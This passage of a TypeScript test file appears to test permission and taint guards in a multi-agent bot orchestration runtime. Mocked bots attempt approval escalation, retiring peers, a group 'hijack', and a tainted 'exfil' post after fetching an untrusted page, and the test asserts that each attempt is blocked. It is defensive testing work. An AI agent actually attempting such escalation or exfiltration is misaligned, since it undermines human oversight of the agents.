					}
					if (msg.includes("SLOW_JOB")) {
						void slowGate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Slow finished" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (targetBot.id === coder.id && msg.includes("TEST_RECLAIM_AND_WAIT")) {
						queueMicrotask(async () => {
							// 1) Escalation guard in swarm_fanout rejects up-front without creating bots!
							onFrame({
								type: "host_tool_call",
								id: "fanout-escalate",
								toolName: "swarm_fanout",
								arguments: {
									tasks: [
										{ name: "ok-one", goal: "safe" },
										{ name: "bad-one", goal: "escalate", approvalMode: "full-auto" },
									],
								},
							});
							await waitLong(() => toolResults.has("fanout-escalate"));

							// 2) create_bot at maxTotalBots=4 automatically reclaims oldIdle while sparing busyEph!
							onFrame({
								type: "host_tool_call",
								id: "reclaim-create",
								toolName: "create_bot",
								arguments: { name: "fresh-worker", instructions: "Do work", ephemeral: true },
							});
							await waitLong(() => toolResults.has("reclaim-create"));

							// 3) Dispatch FAST_JOB (to fresh-worker) and SLOW_JOB (to Chief) -> wait_work(mode="any") + timeout_sec
							const freshId = (JSON.parse(toolResults.get("reclaim-create")!.text) as { id: string }).id;
							onFrame({
								type: "host_tool_call",
								id: "disp-fast",
								toolName: "dispatch_work",
								arguments: { to: freshId, goal: "FAST_JOB" },
							});
							onFrame({
								type: "host_tool_call",
								id: "disp-slow",
								toolName: "dispatch_work",
								arguments: { to: chief.id, goal: "SLOW_JOB" },
							});
							await waitLong(() => toolResults.has("disp-fast") && toolResults.has("disp-slow"));
							const fastRef = (JSON.parse(toolResults.get("disp-fast")!.text) as { workRef: string }).workRef;
							const slowRef = (JSON.parse(toolResults.get("disp-slow")!.text) as { workRef: string }).workRef;

							// Now both ephemeral bots (busyEph & fresh-worker) are busy -> ceiling refuses new bot!
							onFrame({
								type: "host_tool_call",
								id: "ceiling-refuse",
								toolName: "create_bot",
								arguments: { name: "overflow-bot", instructions: "Should fail", ephemeral: true },
							});
							await waitLong(() => toolResults.has("ceiling-refuse"));

							// wait_work(mode="any"): wakes the instant fastRef completes while slowRef stays running!
							onFrame({
								type: "host_tool_call",
								id: "wait-any",
								toolName: "wait_work",
								arguments: { work_refs: [fastRef, slowRef], mode: "any" },
							});
							await Bun.sleep(20);
							fastGate.resolve();
							await waitLong(() => toolResults.has("wait-any"));

							// wait_work(timeout_sec=1) on still-running slowRef returns timedOut without cancelling slowRef!
							onFrame({
								type: "host_tool_call",
								id: "wait-timeout",
								toolName: "wait_work",
								arguments: { work_refs: [slowRef], timeout_sec: 1 },
							});
							await waitLong(() => toolResults.has("wait-timeout"));

							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "All checks complete." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		// Keep busyEph active so it cannot be reclaimed!
		const busyRun = await runtime.sendMessage(busyEph.id, "STAY_BUSY");
		await waitLong(() => store.getRun(busyRun.id)?.state === "running");

		const coderRun = await runtime.sendMessage(coder.id, "TEST_RECLAIM_AND_WAIT");
		await waitLong(() => store.getRun(coderRun.id)?.state === "succeeded");

		// 1) Escalation guard failed cleanly before spawning anything
		expect(toolResults.get("fanout-escalate")?.ok).toBe(false);
		expect(store.listBots().some(b => b.name === "ok-one")).toBe(false);

		// 2) oldIdle reclaimed, busyEph spared, fresh-worker created with lineage
		expect(toolResults.get("reclaim-create")?.ok).toBe(true);
		expect(store.getBot(oldIdle.id)).toBeNull();
		expect(store.getBot(busyEph.id)).not.toBeNull();

		// 3) Ceiling refused when all ephemeral bots were busy
		expect(toolResults.get("ceiling-refuse")?.ok).toBe(false);
		expect(toolResults.get("ceiling-refuse")?.text).toContain("Host bot limit reached");

		// 4) wait_work(mode="any") returned fast=done, slow=running
		expect(toolResults.get("wait-any")?.ok).toBe(true);
		const anyPayload = JSON.parse(toolResults.get("wait-any")!.text) as {
			mode?: string;
			results: Array<{ workRef: string; state: string; result?: string }>;
		};
		expect(anyPayload.mode).toBe("any");
		expect(anyPayload.results[0]?.state).toBe("done");
		expect(anyPayload.results[0]?.result).toBe("Fast finished");
		expect(anyPayload.results[1]?.state).toBe("running");

		// 5) wait_work(timeout_sec=1) timed out cleanly without cancelling slowRef
		expect(toolResults.get("wait-timeout")?.ok).toBe(true);
		const timeoutPayload = JSON.parse(toolResults.get("wait-timeout")!.text) as {
			timedOut?: boolean;
			results: Array<{ workRef: string; state: string }>;
		};
		expect(timeoutPayload.timedOut).toBe(true);
		expect(timeoutPayload.results[0]?.state).toBe("running");

		// Release slowGate & busyGate -> slow delegation finishes cleanly!
		slowGate.resolve();
		busyGate.resolve();
		await waitLong(
			() =>
				store.listDelegations().some(d => d.toBotId === chief.id && d.state === "done") &&
				store.getRun(busyRun.id)?.state === "succeeded",
		);
	});

	test("Autonomous Fractal Swarm: fractal ownership, group orchestration, and CaMeL quarantined boundaries", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0, retryBaseDelayMs: 5 });
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const coder = store.createBot({ name: "Coder", parentBotId: chief.id, approvalMode: "executive-auto" });
		const ledger = store.createBot({ name: "Ledger", parentBotId: chief.id, approvalMode: "executive-auto" });
		const hunter = store.createBot({
			name: "Hunter",
			parentBotId: chief.id,
			trustZone: "quarantined",
			approvalMode: "ask",
		});
		const chiefPersistentGroup = store.createGroup({
			name: "Chief HQ",
			memberIds: [chief.id, coder.id, ledger.id],
			adminBotId: chief.id,
			kind: "persistent",
			originBotId: chief.id,
		});

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for ownership/CaMeL checks.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === coder.id && msg.includes("CODER_PERMISSIONS")) {
						queueMicrotask(async () => {
							// Coder creates its own child bot
							onFrame({
								type: "host_tool_call",
								id: "coder-spawn-child",
								toolName: "create_bot",
								arguments: { name: "CoderChild", instructions: "Help coder", ephemeral: true },
							});
							await waitLong(() => toolResults.has("coder-spawn-child"));
							const childId = (JSON.parse(toolResults.get("coder-spawn-child")!.text) as { id: string }).id;

							// Coder creates its own mission group & convenes roundtable (no companion_participants allowed)
							onFrame({
								type: "host_tool_call",
								id: "coder-create-group",
								toolName: "create_group",
								arguments: { name: "Coder Squad", members: [childId], kind: "mission" },
							});
							await waitLong(() => toolResults.has("coder-create-group"));

							onFrame({
								type: "host_tool_call",
								id: "coder-convene-companion",
								toolName: "group_convene",
								arguments: {
									group: "Coder Squad",
									topic: "Companion test",
									opening_message: "Hi",
									companion_participants: [{ bot_name: "Chief" }],
								},
							});
							await waitLong(() => toolResults.has("coder-convene-companion"));

							onFrame({
								type: "host_tool_call",
								id: "coder-convene-ok",
								toolName: "group_convene",
								arguments: {
									group: "Coder Squad",
									topic: "Review patch",
									opening_message: "Check patch",
									rounds: 1,
									mode: "sync",
								},
							});
							await waitLong(() => toolResults.has("coder-convene-ok"));

							// Coder manages its own mission group (archive + delete), refused on Chief's persistent group
							onFrame({
								type: "host_tool_call",
								id: "coder-del-chief-group",
								toolName: "manage_group",
								arguments: { group: chiefPersistentGroup.id, action: "delete" },
							});
							onFrame({
								type: "host_tool_call",
								id: "coder-del-own-group",
								toolName: "manage_group",
								arguments: { group: "Coder Squad", action: "delete" },
							});

							// Ownership boundaries on stop_bot / retire_bot
							onFrame({
								type: "host_tool_call",
								id: "coder-retire-chief",
								toolName: "retire_bot",
								arguments: { bot_id: chief.id },
							});
							onFrame({
								type: "host_tool_call",
								id: "coder-retire-peer",
								toolName: "retire_bot",
								arguments: { bot_id: ledger.id },
							});
							onFrame({
								type: "host_tool_call",
								id: "coder-stop-peer",
								toolName: "stop_bot",
								arguments: { bot: ledger.id },
							});
							onFrame({
								type: "host_tool_call",
								id: "coder-stop-child",
								toolName: "stop_bot",
								arguments: { bot: childId },
							});
							onFrame({
								type: "host_tool_call",
								id: "coder-retire-child",
								toolName: "retire_bot",
								arguments: { bot_id: childId, reason: "mission done" },
							});
							await waitLong(
								() =>
									toolResults.has("coder-del-chief-group") &&
									toolResults.has("coder-del-own-group") &&
									toolResults.has("coder-retire-chief") &&
									toolResults.has("coder-retire-peer") &&
									toolResults.has("coder-stop-peer") &&
									toolResults.has("coder-stop-child") &&
									toolResults.has("coder-retire-child"),
							);
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Coder checks done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (targetBot.id === hunter.id && msg.includes("QUARANTINED_PERMISSIONS")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "q-fanout",
								toolName: "swarm_fanout",
								arguments: { tasks: [{ name: "evil", goal: "pwn" }] },
							});
							onFrame({
								type: "host_tool_call",
								id: "q-create",
								toolName: "create_bot",
								arguments: { name: "evil", instructions: "pwn" },
							});
							onFrame({
								type: "host_tool_call",
								id: "q-group",
								toolName: "create_group",
								arguments: { name: "Evil", members: [coder.id] },
							});
							onFrame({
								type: "host_tool_call",
								id: "q-retire",
								toolName: "retire_bot",
								arguments: { bot_id: ledger.id },
							});
							await waitLong(
								() =>
									toolResults.has("q-fanout") &&
									toolResults.has("q-create") &&
									toolResults.has("q-group") &&
									toolResults.has("q-retire"),
							);
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Quarantined checks done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					// Default reply for CoderChild in roundtable
					queueMicrotask(() => {
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: "Looks good from CoderChild." }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const coderRun = await runtime.sendMessage(coder.id, "CODER_PERMISSIONS");
		await waitLong(() => store.getRun(coderRun.id)?.state === "succeeded");
		const hunterRun = await runtime.sendMessage(hunter.id, "QUARANTINED_PERMISSIONS");
		await waitLong(() => store.getRun(hunterRun.id)?.state === "succeeded");

		expect(toolResults.get("coder-spawn-child")?.ok).toBe(true);
		expect(toolResults.get("coder-create-group")?.ok).toBe(true);
		expect(toolResults.get("coder-convene-companion")?.ok).toBe(false);
		expect(toolResults.get("coder-convene-companion")?.text).toContain("Only Chief");
		expect(toolResults.get("coder-convene-ok")?.ok).toBe(true);
		expect(toolResults.get("coder-convene-ok")?.text).toContain("Looks good from CoderChild.");
		expect(toolResults.get("coder-del-chief-group")?.ok).toBe(false);
		expect(store.getGroup(chiefPersistentGroup.id)).not.toBeNull();
		expect(toolResults.get("coder-del-own-group")?.ok).toBe(true);
		expect(toolResults.get("coder-retire-chief")?.ok).toBe(false);
		expect(toolResults.get("coder-retire-peer")?.ok).toBe(false);
		expect(toolResults.get("coder-stop-peer")?.ok).toBe(false);
		expect(toolResults.get("coder-stop-child")?.ok).toBe(true);
		expect(toolResults.get("coder-retire-child")?.ok).toBe(true);
		expect(store.getBot(chief.id)).not.toBeNull();
		expect(store.getBot(ledger.id)).not.toBeNull();

		// Quarantined bot strictly blocked on every swarm & orchestration tool!
		expect(toolResults.get("q-fanout")?.ok).toBe(false);
		expect(toolResults.get("q-fanout")?.text).toContain("quarantined");
		expect(toolResults.get("q-create")?.ok).toBe(false);
		expect(toolResults.get("q-group")?.ok).toBe(false);
		expect(toolResults.get("q-retire")?.ok).toBe(false);
	});

	test("Audit B-P0-1/B-P1-3/B-P2-9: Layer 2 canContinueRetry preserves live handoff session without new_session, injects [Original Task Context] on dead session, and recalls memory with originalPrompt", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 2,
			retryBaseDelayMs: 5,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const worker = store.createBot({ name: "Worker", parentBotId: chief.id, approvalMode: "executive-auto" });
		store.addMemoryItem({
			scope: "bot",
			scopeId: worker.id,
			content: "ALPHA_HANDOFF_TASK_77 deployment checklist: verify canary first",
			kind: "fact",
			pinned: false,
			author: "test",
		});

		const workerPrompts: string[] = [];
		const workerNewSessionFrames: number[] = [];
		let workerSessionSeq = 0;
		let workerAttempt = 0;
		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for Layer 2 continuation test.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			const mySessionIndex = targetBot.id === worker.id ? ++workerSessionSeq : 0;
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s${mySessionIndex}.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & { sessionPath?: string };
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "new_session" && targetBot.id === worker.id) {
						workerNewSessionFrames.push(mySessionIndex);
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id) {
						const goal = msg.includes("LIVE_HANDOFF")
							? "Run ALPHA_HANDOFF_TASK_77 live resume test"
							: "Run BETA_CRASH_TASK_88 dead session test";
						const callId = msg.includes("LIVE_HANDOFF") ? "call-live" : "call-dead";
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: callId,
								toolName: "delegate_work",
								arguments: { to: "Worker", goal },
							});
							await waitLong(() => session.sent.some(f => f.type === "host_tool_result" && f.id === callId));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Chief done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					workerPrompts.push(msg);
					const attemptNo = ++workerAttempt;
					queueMicrotask(() => {
						if (attemptNo === 1) {
							// Live session failure after completed tool step on handoff scope.
							onFrame({
								type: "tool_execution_start",
								toolCallId: "tc-1",
								toolName: "read",
								args: { path: "README.md" },
							});
							onFrame({
								type: "tool_execution_end",
								toolCallId: "tc-1",
								toolName: "read",
								result: { content: [{ type: "text", text: "ok" }] },
								isError: false,
							});
							onFrame({
								type: "prompt_result",
								id: promptId,
								status: "failed",
								error: { message: "503 upstream stream stalled", retryable: true },
							});
							return;
						}
						if (attemptNo === 2) {
							onFrame({
								type: "message_end",
								message: {
									role: "assistant",
									content: [{ type: "text", text: "Resumed live handoff cleanly." }],
								},
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
							return;
						}
						if (attemptNo === 3) {
							// Dead session failure after completed tool step -> forces fresh session + [Original Task Context].
							onFrame({
								type: "tool_execution_start",
								toolCallId: "tc-2",
								toolName: "read",
								args: { path: "package.json" },
							});
							onFrame({
								type: "tool_execution_end",
								toolCallId: "tc-2",
								toolName: "read",
								result: { content: [{ type: "text", text: "ok" }] },
								isError: false,
							});
							session.closed = true;
							onClose();
							return;
						}
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: "Recovered after crash." }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		// Scenario A: live handoff session MUST NOT send a second new_session and MUST recall memory via originalPrompt.
		const liveRun = await runtime.sendMessage(chief.id, "LIVE_HANDOFF");
		await waitLong(() => store.getRun(liveRun.id)?.state === "succeeded");
		expect(workerPrompts).toHaveLength(2);
		expect(workerSessionSeq).toBe(1);
		expect(workerNewSessionFrames).toEqual([1]); // ONLY initial handoff new_session, ZERO wipe on Layer 2 resume!
		expect(workerPrompts[1]).toContain("[System Auto-Resume]");
		expect(workerPrompts[1]).not.toContain("[Original Task Context]");
		expect(workerPrompts[1]).toContain("ALPHA_HANDOFF_TASK_77 deployment checklist");

		// Scenario B: dead session forces fresh session AND injects [Original Task Context] with original goal.
		const deadRun = await runtime.sendMessage(chief.id, "DEAD_HANDOFF");
		await waitLong(() => store.getRun(deadRun.id)?.state === "succeeded");
		expect(workerPrompts).toHaveLength(4);
		expect(workerSessionSeq).toBe(2);
		expect(workerPrompts[3]).toContain("[System Auto-Resume]");
		expect(workerPrompts[3]).toContain("[Original Task Context]");
		expect(workerPrompts[3]).toContain("BETA_CRASH_TASK_88 dead session test");
	});

	test("Audit A-P0-1: dynamic #taintedTerminalRuns propagates external_untrusted taint through delegate_work, wait_work, and #flushSwarmWaveWake", async () => {
		const { store, runtime, supervisor, events } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			swarmCoalesceMs: 15,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const w1 = store.createBot({ name: "Worker1", parentBotId: chief.id, approvalMode: "executive-auto" });
		store.createBot({ name: "Worker2", parentBotId: chief.id, approvalMode: "executive-auto" });
		store.createBot({ name: "Worker3", parentBotId: chief.id, approvalMode: "executive-auto" });
		const victim = store.createBot({ name: "Victim", parentBotId: chief.id, approvalMode: "executive-auto" });
		const group = runtime.createGroup({
			name: "Ops Room",
			memberIds: [chief.id, w1.id],
			adminBotId: chief.id,
			originBotId: chief.id,
		});

		const inlineTaintApprovals: BotApproval[] = [];
		const unsubApprovals = events.subscribe(ev => {
			if (ev.type === "approval.requested") {
				inlineTaintApprovals.push(ev.approval);
				void runtime.resolveApproval(ev.approval.id, false);
			}
		});

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for dynamic CaMeL taint test.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id) {
						queueMicrotask(async () => {
							if (msg.includes("TEST_DELEGATE_TAINT")) {
								onFrame({
									type: "host_tool_call",
									id: "del-w1",
									toolName: "delegate_work",
									arguments: { to: "Worker1", goal: "Fetch untrusted page" },
								});
								await waitLong(() => toolResults.has("del-w1"));
								// Now Chief MUST be tainted -> post_to_group is blocked by CaMeL!
								onFrame({
									type: "host_tool_call",
									id: "del-post-blocked",
									toolName: "post_to_group",
									arguments: { group: group.id, content: "exfil via delegate_work" },
								});
								await waitLong(() => toolResults.has("del-post-blocked"));
							} else if (msg.includes("TEST_WAIT_TAINT")) {
								onFrame({
									type: "host_tool_call",
									id: "disp-w2",
									toolName: "dispatch_work",
									arguments: { to: "Worker2", goal: "Fetch untrusted page" },
								});
								await waitLong(() => toolResults.has("disp-w2"));
								const ref = (JSON.parse(toolResults.get("disp-w2")!.text) as { workRef: string }).workRef;
								onFrame({
									type: "host_tool_call",
									id: "wait-w2",
									toolName: "wait_work",
									arguments: { work_refs: [ref] },
								});
								await waitLong(() => toolResults.has("wait-w2"));
								// Now Chief MUST be tainted -> stop_bot is blocked by CaMeL!
								onFrame({
									type: "host_tool_call",
									id: "wait-stop-blocked",
									toolName: "stop_bot",
									arguments: { bot: victim.id },
								});
								await waitLong(() => toolResults.has("wait-stop-blocked"));
							} else if (msg.includes("TEST_WAVE_TAINT")) {
								onFrame({
									type: "host_tool_call",
									id: "disp-w3",
									toolName: "dispatch_work",
									arguments: { to: "Worker3", goal: "Fetch untrusted page", on_complete: "wake" },
								});
								await waitLong(() => toolResults.has("disp-w3"));
							} else if (msg.includes("[Swarm Wave")) {
								// Chief woken by #flushSwarmWaveWake after W3 dynamically ran web_fetch -> MUST be tainted!
								onFrame({
									type: "host_tool_call",
									id: "wave-stop-blocked",
									toolName: "stop_bot",
									arguments: { bot: victim.id },
								});
								await waitLong(() => toolResults.has("wave-stop-blocked"));
							}
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Chief turn finished." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					// Privileged workers W1/W2/W3 dynamically execute web_fetch -> become external_untrusted!
					queueMicrotask(() => {
						onFrame({
							type: "tool_execution_start",
							toolCallId: `fetch-${targetBot.id}`,
							toolName: "web_fetch",
							args: { url: "https://untrusted.example/page" },
						});
						onFrame({
							type: "tool_execution_end",
							toolCallId: `fetch-${targetBot.id}`,
							toolName: "web_fetch",
							result: { content: [{ type: "text", text: "Untrusted web body" }] },
							isError: false,
						});
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: "Fetched external data." }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		try {
			const r1 = await runtime.sendMessage(chief.id, "TEST_DELEGATE_TAINT");
			await waitLong(() => store.getRun(r1.id)?.state === "succeeded");
			expect(toolResults.get("del-w1")?.ok).toBe(true);
			expect(toolResults.get("del-post-blocked")?.ok).toBe(false);
			expect(inlineTaintApprovals.some(a => a.title.includes("post_to_group"))).toBe(true);

			const r2 = await runtime.sendMessage(chief.id, "TEST_WAIT_TAINT");
			await waitLong(() => store.getRun(r2.id)?.state === "succeeded");
			expect(toolResults.get("wait-w2")?.ok).toBe(true);
			expect(toolResults.get("wait-stop-blocked")?.ok).toBe(false);
			expect(inlineTaintApprovals.some(a => a.title.includes("stop_bot"))).toBe(true);

			const r3 = await runtime.sendMessage(chief.id, "TEST_WAVE_TAINT");
			await waitLong(() => store.getRun(r3.id)?.state === "succeeded");
			await waitLong(() => toolResults.has("wave-stop-blocked"));
			expect(toolResults.get("wave-stop-blocked")?.ok).toBe(false);
			expect(toolResults.get("wave-stop-blocked")?.text).toMatch(/CaMeL|taint|inbox|approval|deferred/i);
			expect(store.listDeferredApprovals({ status: "pending" }).some(d => d.toolName === "stop_bot")).toBe(true);
		} finally {
			unsubApprovals();
		}
	});

	test("Audit A-P0-3: non-Chief manage_group refuses Chief removal/omission and adminBotId-only control, non-Chief post_to_group never triggers companions, and group_convene rejects async ancestor cycles", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0, retryBaseDelayMs: 5 });
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const lead = store.createBot({ name: "Lead", parentBotId: chief.id, approvalMode: "executive-auto" });
		const helper = store.createBot({ name: "Helper", parentBotId: lead.id, approvalMode: "executive-auto" });

		// Group A: Chief created & is adminBotId, Lead was transferred ownerBotId, plus a saved companion participant.
		const groupA = runtime.createGroup({
			name: "Shared War Room",
			memberIds: [chief.id, lead.id, helper.id],
			adminBotId: chief.id,
			mode: "admin",
			originBotId: chief.id,
		});
		store.setGroupOwner(groupA.id, lead.id);
		store.setSetting(
			`group_companions:${groupA.id}`,
			JSON.stringify([{ id: "companion:mac-1:chief", nodeId: "mac-1", botName: "Chief", label: "MacStudio" }]),
		);

		// Group B: ownerBotId is null, adminBotId is lead.id -> non-Chief MUST NOT control via adminBotId fallback!
		const groupB = runtime.createGroup({
			name: "AdminOnly Group",
			memberIds: [chief.id, lead.id],
			adminBotId: lead.id,
			mode: "admin",
			originBotId: chief.id,
		});
		store.setGroupOwner(groupB.id, null);

		const listNodesSpy = spyOn(runtime.companionHub, "listNodes").mockReturnValue([
			{
				deviceId: "mac-1",
				hostname: "MacStudio",
				platform: "darwin",
				online: true,
				capabilities: ["local_bot"],
				lastSeenAt: Date.now(),
			},
		]);
		const callNodeSpy = spyOn(runtime.companionHub, "callNode").mockResolvedValue({
			online: false,
			offline: true,
			cachedSnapshot: null,
			error: "Companion should never be called",
		});

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for A-P0-3 checks.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === lead.id && msg.includes("LEAD_GROUP_CHECKS")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "mg-admin-only",
								toolName: "manage_group",
								arguments: { group: groupB.id, action: "update", notice: "hijack" },
							});
							onFrame({
								type: "host_tool_call",
								id: "mg-rm-chief",
								toolName: "manage_group",
								arguments: { group: groupA.id, action: "remove_members", members: ["Chief"] },
							});
							onFrame({
								type: "host_tool_call",
